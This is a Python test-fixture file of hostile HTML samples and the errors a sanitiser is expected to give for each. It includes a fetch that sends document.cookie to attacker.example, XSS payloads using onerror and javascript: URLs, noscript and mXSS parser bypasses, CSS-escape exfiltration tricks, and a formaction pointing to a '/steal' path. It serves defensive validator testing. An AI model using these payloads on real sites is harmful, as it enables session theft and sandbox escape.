"""Exact untrusted HTML samples; pure validator owns the full corpus, Tool/PG owns persistence boundaries."""

from __future__ import annotations

_HEAD = '<!doctype html><html><head><meta charset="utf-8"><style>body{font-family:sans-serif}</style></head>'
_MOTION_FRAME = '<main data-motion-canvas><section class="motion-frame" data-duration="3">Frame</section></main>'
_EXTERNAL = "https://attacker.example"
_INPUT_VIOLATION = '<input> elements require type="checkbox" or type="radio".'


def _probe(body: str, *, head: str = _HEAD) -> str:
    return f"{head}<body><h1>Probe</h1>{body}</body></html>"


def _head_probe(head_extra: str) -> str:
    return _probe("", head=_HEAD.replace("<style>", f"{head_extra}<style>", 1))


_REJECTED: dict[str, tuple[str, str]] = {
    "canonical_html_too_large": (
        _probe("<pre>" + "&" * 110_000 + "</pre>"),
        "HTML exceeds the 512KB limit.",
    ),
    "deeply_nested_html": (
        _probe("<div>" * 2_000 + "Nested" + "</div>" * 2_000),
        "HTML nesting exceeds the 128-element limit.",
    ),
    # The 25 sandbox probes from the tool-review smoke run.
    "script_tag": (
        _probe(f"<script>fetch('{_EXTERNAL}/x?c='+document.cookie)</script>"),
        "Unsupported HTML tag <script>.",
    ),
    "svg_script": (_probe("<svg><script>alert(1)</script></svg>"), "Unsupported HTML tag <script>."),
    "inline_onerror": (
        _probe('<img src="data:image/png;base64,AAAA" onerror="alert(1)">'),
        "Inline event handlers are not supported.",
    ),
    "javascript_href": (
        _probe('<a href="javascript:alert(1)">x</a>'),
        "External or active URL is not supported in href.",
    ),
    "svg_animate_href_js": (
        _probe(
            '<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text x="10" y="20">c</text></a></svg>'
        ),
        "External or active URL is not supported in href.",
    ),
    "svg_set_href_external": (
        _probe(f'<svg><image width="10" height="10"><set attributeName="href" to="{_EXTERNAL}/p.png"/></image></svg>'),
        "External or active URL is not supported in href.",
    ),
    "external_img": (_probe(f'<img src="{_EXTERNAL}/pixel.png">'), "External or active URL is not supported in src."),
    "external_stylesheet": (
        _head_probe(f'<link rel="stylesheet" href="{_EXTERNAL}/x.css">'),
        "Only Google Fonts stylesheet/preconnect links are supported.",
    ),
    "css_url_external": (
        _probe(f'<div style="background:url({_EXTERNAL}/p.png)">x</div>'),
        "Remote, relative, or active CSS url() values are not supported.",
    ),
    "css_import": (_head_probe(f"<style>@import '{_EXTERNAL}/x.css';</style>"), "CSS @import is not supported."),
    "css_image_set_external": (
        _head_probe(f'<style>body{{background-image:image-set("{_EXTERNAL}/p.png" 1x)}}</style>'),
        "CSS image-set() is not supported.",
    ),
    "css_escaped_url": (
        _head_probe(f"<style>body{{background:u\\72l({_EXTERNAL}/p.png)}}</style>"),
        "Remote, relative, or active CSS url() values are not supported.",
    ),
    "css_font_face_src_external": (
        _head_probe(f"<style>@font-face{{font-family:x;src:url({_EXTERNAL}/f.woff)}}</style>"),
        "Remote, relative, or active CSS url() values are not supported.",
    ),
    "meta_refresh": (
        _head_probe(f'<meta http-equiv="refresh" content="0;url={_EXTERNAL}">'),
        "meta http-equiv is not supported in HTML canvas artifacts.",
    ),
    "base_tag": (_head_probe(f'<base href="{_EXTERNAL}/">'), "Unsupported HTML tag <base>."),
    "iframe_srcdoc": (_probe('<iframe srcdoc="<script>alert(1)</script>"></iframe>'), "Unsupported HTML tag <iframe>."),
    "object_embed": (_probe(f'<object data="{_EXTERNAL}/x.swf"></object>'), "Unsupported HTML tag <object>."),
    "form_tag": (_probe(f'<form action="{_EXTERNAL}"><button>go</button></form>'), "Unsupported HTML tag <form>."),
    "svg_use_external": (
        _probe(f'<svg><use href="{_EXTERNAL}/s.svg#a"/></svg>'),
        "External or active URL is not supported in href.",
    ),
    "video_source_external": (
        _probe(f'<video><source src="{_EXTERNAL}/v.mp4" type="video/mp4"></video>'),
        "External or active URL is not supported in src.",
    ),
    "noscript_parser_differential": (
        _probe('<noscript><p title="</noscript><img src=x onerror=alert(1)>"></p></noscript>'),
        "Unsupported HTML tag <noscript>.",
    ),
    "comment_head_csp_displacement": (
        f'<!-- <head> --><!doctype html><html><head><style>body{{background-image:image-set("{_EXTERNAL}/p.png" 1x)}}'
        "</style></head><body>hi</body></html>",
        "CSS image-set() is not supported.",
    ),
    "link_icon_googlefonts_host": (
        _head_probe('<link rel="icon" href="https://fonts.googleapis.com/favicon.ico">'),
        "Only Google Fonts stylesheet/preconnect links are supported.",
    ),
    "data_html_in_img": (
        _probe('<img src="data:text/html,<script>alert(1)</script>">'),
        "External or active URL is not supported in src.",
    ),
    "svg_data_image_with_script": (
        _probe(
            '<img src="data:image/svg+xml;base64,'
            'PHN2ZyB4bWxucz0naHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmcnIG9ubG9hZD0nYWxlcnQoMSknLz4=">'
        ),
        "Inline event handlers are not supported.",
    ),
    # Bypasses confirmed in headless Chromium against the SPA renderer.
    "displaced_escaped_url": (
        f"<!-- <head> --><!doctype html><html><head><style>body{{background:u\\72l({_EXTERNAL}/d.png)}}</style>"
        "</head><body>hi</body></html>",
        "Remote, relative, or active CSS url() values are not supported.",
    ),
    "displaced_svg_set_href": (
        '<!-- <head> --><!doctype html><html><head></head><body><svg><image width="10" height="10">'
        f'<set attributeName="href" to="{_EXTERNAL}/d.png"/></image></svg></body></html>',
        "External or active URL is not supported in href.",
    ),
    "header_no_head_displacement": (
        "<!doctype html><html><body><header>Hi</header>"
        f'<style>body{{background-image:image-set("{_EXTERNAL}/h.png" 1x)}}</style></body></html>',
        "CSS image-set() is not supported.",
    ),
    "motion_noscript_img_onerror": (
        _probe("<noscript><p title=\"</noscript><img src=x onerror='parent.postMessage(1,`*`)'>\"></p></noscript>"),
        "Unsupported HTML tag <noscript>.",
    ),
    # Variants of the same classes.
    "webkit_image_set": (
        _probe(f"<div style=\"background:-webkit-image-set('{_EXTERNAL}/w.png' 1x)\">x</div>"),
        "CSS image-set() is not supported.",
    ),
    "escaped_image_set": (
        _head_probe(f'<style>body{{background:\\69mage-set("{_EXTERNAL}/e.png" 1x)}}</style>'),
        "CSS image-set() is not supported.",
    ),
    "escaped_import": (_head_probe(f"<style>@\\69mport '{_EXTERNAL}/x.css';</style>"), "CSS @import is not supported."),
    "svg_set_xlink_href": (
        _probe(f'<svg><image><set attributeName="xlink:href" to="{_EXTERNAL}/x.png"/></image></svg>'),
        "External or active URL is not supported in xlink:href.",
    ),
    "svg_animate_values_list": (
        _probe('<svg><a><animate attributeName="HREF" values="#a; javascript:alert(1)"/></a></svg>'),
        "External or active URL is not supported in href.",
    ),
    "svg_presentation_fill_url": (
        _probe(f'<svg><rect fill="url({_EXTERNAL}/p.svg#g)"/></svg>'),
        "Remote, relative, or active CSS url() values are not supported.",
    ),
    "body_background_attr": (
        f'{_HEAD}<body background="{_EXTERNAL}/bg.png"><h1>Probe</h1></body></html>',
        "External or active URL is not supported in background.",
    ),
    # Script-free controls: only checkbox and radio inputs; nothing that accepts text, files, or submits.
    "input_text": (_probe('<input type="text" placeholder="Email">'), _INPUT_VIOLATION),
    "input_password": (_probe('<input type="password" placeholder="Password">'), _INPUT_VIOLATION),
    "input_missing_type": (_probe("<input placeholder=Password>"), _INPUT_VIOLATION),
    "input_hidden": (_probe('<input type="hidden" value="x">'), _INPUT_VIOLATION),
    "input_submit": (_probe('<input type="submit" value="Sign in">'), _INPUT_VIOLATION),
    "input_image": (_probe('<input type="image" src="#a">'), _INPUT_VIOLATION),
    "input_file": (_probe('<input type="file">'), _INPUT_VIOLATION),
    "input_padded_type": (_probe('<input type=" checkbox">'), _INPUT_VIOLATION),
    "svg_namespace_input_is_not_a_checkbox_bypass": (
        _probe('<svg><foreignObject><input type="password"></foreignObject></svg>'),
        _INPUT_VIOLATION,
    ),
    "checkbox_formaction_external": (
        _probe(f'<input type="checkbox" formaction="{_EXTERNAL}/steal">'),
        "External or active URL is not supported in formaction.",
    ),
    "textarea": (_probe("<textarea>Password</textarea>"), "Unsupported HTML tag <textarea>."),
    "form_around_controls": (
        _probe('<form><input type="checkbox" name="a"><select name="b"><option>x</option></select></form>'),
        "Unsupported HTML tag <form>.",
    ),
    "svg_style_mxss": (
        _probe("<svg><style>&lt;/style&gt;&lt;img src=x onerror=alert(1)&gt;</style></svg>"),
        "Style blocks may not contain '<'.",
    ),
}


def _motion(html: str) -> str:
    return html.replace("</body>", f"{_MOTION_FRAME}</body>", 1)


# Script-free interactive controls the validator accepts unchanged in meaning.
_ACCEPTED_CONTROLS: dict[str, str] = {
    "css_radio_tabs": _probe(
        '<div class="tabs"><input type="radio" name="tab" id="t1" checked><label for="t1">Q1</label>'
        '<input type="radio" name="tab" id="t2"><label for="t2">Q2</label>'
        '<section class="p1">Q1 numbers</section><section class="p2">Q2 numbers</section></div>',
        head=_HEAD.replace(
            "<style>body{font-family:sans-serif}",
            "<style>body{font-family:sans-serif}.p2{display:none}"
            ".tabs:has(#t2:checked) .p1{display:none}.tabs:has(#t2:checked) .p2{display:block}",
        ),
    ),
    "checkbox_toggle": _probe(
        '<label><input type="checkbox" id="details-toggle"> Show detail</label><div class="detail">Detail</div>'
    ),
    "select_filter": _probe(
        '<label for="region">Region</label><select id="region"><optgroup label="Americas">'
        '<option value="na" selected>North America</option><option value="sa">South America</option>'
        "</optgroup></select>"
    ),
}
